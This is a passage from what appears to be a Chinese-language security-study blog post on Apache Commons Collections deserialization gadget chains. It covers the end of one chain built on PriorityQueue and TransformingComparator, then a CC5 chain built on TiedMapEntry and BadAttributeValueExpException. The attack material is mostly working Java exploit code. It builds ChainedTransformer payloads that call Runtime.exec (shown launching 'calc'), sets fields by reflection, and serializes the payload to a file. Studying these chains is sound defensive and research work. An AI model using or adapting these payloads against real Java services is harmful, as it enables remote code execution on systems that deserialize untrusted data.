        InstantiateTransformer instantiateTransformer = new InstantiateTransformer(new Class[]{Templates.class},new Object[]{templates});

        InvokerTransformer<Object,Object> invokerTransformer = new InvokerTransformer<>("newTransformer", new Class[]{}, new Object[]{});

        TransformingComparator transformingComparator = new TransformingComparator<>(new ConstantTransformer<>(1));
        PriorityQueue priorityQueue = new PriorityQueue(transformingComparator);

        priorityQueue.add(templates);
        priorityQueue.add(2);

        Class c = transformingComparator.getClass();
        Field transformingComparatorfield =  c.getDeclaredField("transformer");
        transformingComparatorfield.setAccessible(true);
        transformingComparatorfield.set(transformingComparator,invokerTransformer);

        serialize(priorityQueue);
        unserialize("ser.bin");
```

‍

# CC5

CC5其实也是一种排列组合，就是作者在`TiedMapEntry`​中还找到了`toString`​方法也可以调用`LazyMap#get()`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312111541664.png)

​

都是一样的

所以去找了一下谁去调用了`toString`​方法 找到了`\src.zip!\javax\management\BadAttributeValueExpException.java`​

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312111541845.png)

​

那么也是拼接到`LazyMap#get()`​就好了

由于这里组长并没有给出EXP，在自己有一定的理解情况下补充一下

‍

一开始我打算直接加入这一行代码就可以完成逻辑了

```java
BadAttributeValueExpException badAttributeValueExpException = new BadAttributeValueExpException(tiedMapEntry);
```

但是发现并没有成功，所以继续断点看看

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312111541284.png)

​

发现这个`valObj`​是String型的，所以得要用反射去把这个值修改为`TiedMapEntry#ToString`​即可

‍

最后修改为

```java
     Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class}, new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"calc"})} ;

        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);

        HashMap<Object, Object> map = new HashMap<>();
        Map<Object,Object> lazyMap = LazyMap.decorate(map,new ConstantFactory(1));

        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap, "qq");
        lazyMap.remove("qq");

        BadAttributeValueExpException badAttributeValueExpException = new BadAttributeValueExpException(null);
        Class b = badAttributeValueExpException.getClass();
        Field bfield =  b.getDeclaredField("val");
        bfield.setAccessible(true);
        bfield.set(badAttributeValueExpException,tiedMapEntry);

        Class c = LazyMap.class;
        Field factoryfield = c.getDeclaredField("factory");
        factoryfield.setAccessible(true);
        factoryfield.set(lazyMap,chainedTransformer);

//        serialize(badAttributeValueExpException);
        unserialize("ser.bin");
```

‍

# 总结

其实CC的精髓，就是去找谁的`readObject`​可以传任意调用对象，并且可以走到 `transform`​里头来进行动态类加载或者任意方法调用

最后附上CC的结构图 我个人觉得还是画得比较清晰的

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312111541063.png)

​
